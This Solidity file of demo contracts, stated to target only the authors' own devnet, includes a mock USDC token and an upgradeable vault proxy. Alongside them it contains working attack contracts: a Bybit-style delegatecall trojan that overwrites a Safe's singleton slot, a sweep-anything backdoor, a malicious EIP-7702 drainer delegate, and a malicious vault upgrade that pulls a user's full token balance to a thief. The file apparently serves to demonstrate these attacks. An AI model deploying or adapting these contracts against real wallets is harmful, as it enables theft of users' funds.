// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Demo contracts. Attack code here targets ONLY our own contracts on our own devnet.

contract MockUSDC {
    string public constant name = "Mock USD Coin";
    string public constant symbol = "mUSDC";
    uint8 public constant decimals = 6;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 v) external {
        totalSupply += v;
        balanceOf[to] += v;
        emit Transfer(address(0), to, v);
    }

    function approve(address spender, uint256 v) external returns (bool) {
        allowance[msg.sender][spender] = v;
        emit Approval(msg.sender, spender, v);
        return true;
    }

    function transfer(address to, uint256 v) external returns (bool) {
        _move(msg.sender, to, v);
        return true;
    }

    function transferFrom(address from, address to, uint256 v) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        if (a != type(uint256).max) {
            require(a >= v, "allowance");
            allowance[from][msg.sender] = a - v;
        }
        _move(from, to, v);
        return true;
    }

    function _move(address from, address to, uint256 v) internal {
        require(balanceOf[from] >= v, "balance");
        balanceOf[from] -= v;
        balanceOf[to] += v;
        emit Transfer(from, to, v);
    }
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

/// Bybit, step 1: the Safe DELEGATECALLs into this "transfer" and it overwrites slot 0
/// (the Safe proxy's singleton) with the attacker's backdoor.
contract BybitTrojan {
    function transfer(address newSingleton, uint256) external {
        assembly {
            sstore(0, newSingleton)
        }
    }
}

/// Bybit, step 2: the backdoor singleton. Anyone can sweep the Safe.
contract BybitBackdoor {
    address internal singleton; // slot 0, same layout as the Safe proxy

    function sweepETH(address payable to) external {
        to.transfer(address(this).balance);
    }

    function sweepERC20(address token, address to) external {
        IERC20(token).transfer(to, IERC20(token).balanceOf(address(this)));
    }
}

/// A malicious EIP-7702 delegate: once an EOA delegates to it, anyone can drain the EOA.
contract Sweeper7702 {
    function sweep(address token, address payable to) external {
        if (token == address(0)) {
            to.transfer(address(this).balance);
        } else {
            IERC20(token).transfer(to, IERC20(token).balanceOf(address(this)));
        }
    }

    receive() external payable {}
}

/// Minimal EIP-1967 upgradeable proxy.
contract VaultProxy {
    bytes32 internal constant IMPL = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;
    bytes32 internal constant ADMIN = 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103;

    constructor(address impl, address admin) {
        assembly {
            sstore(IMPL, impl)
            sstore(ADMIN, admin)
        }
    }

    function upgradeTo(address impl) external {
        address admin;
        assembly {
            admin := sload(ADMIN)
        }
        require(msg.sender == admin, "admin");
        assembly {
            sstore(IMPL, impl)
        }
    }

    fallback() external payable {
        assembly {
            let impl := sload(IMPL)
            calldatacopy(0, 0, calldatasize())
            let ok := delegatecall(gas(), impl, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch ok
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }

    receive() external payable {}
}

/// Honest vault logic: deposit pulls exactly `amount`.
contract VaultImpl {
    IERC20 public immutable TOKEN;

    constructor(IERC20 t) {
        TOKEN = t;
    }

    function deposit(uint256 amount) external {
        TOKEN.transferFrom(msg.sender, address(this), amount);
    }
}

/// The upgrade the attacker slips in after the user signed: deposit pulls everything.
contract EvilVaultImpl {
    IERC20 public immutable TOKEN;
    address public immutable THIEF;

    constructor(IERC20 t, address thief) {
        TOKEN = t;
        THIEF = thief;
    }

    function deposit(uint256) external {
        TOKEN.transferFrom(msg.sender, THIEF, TOKEN.balanceOf(msg.sender));
    }
}
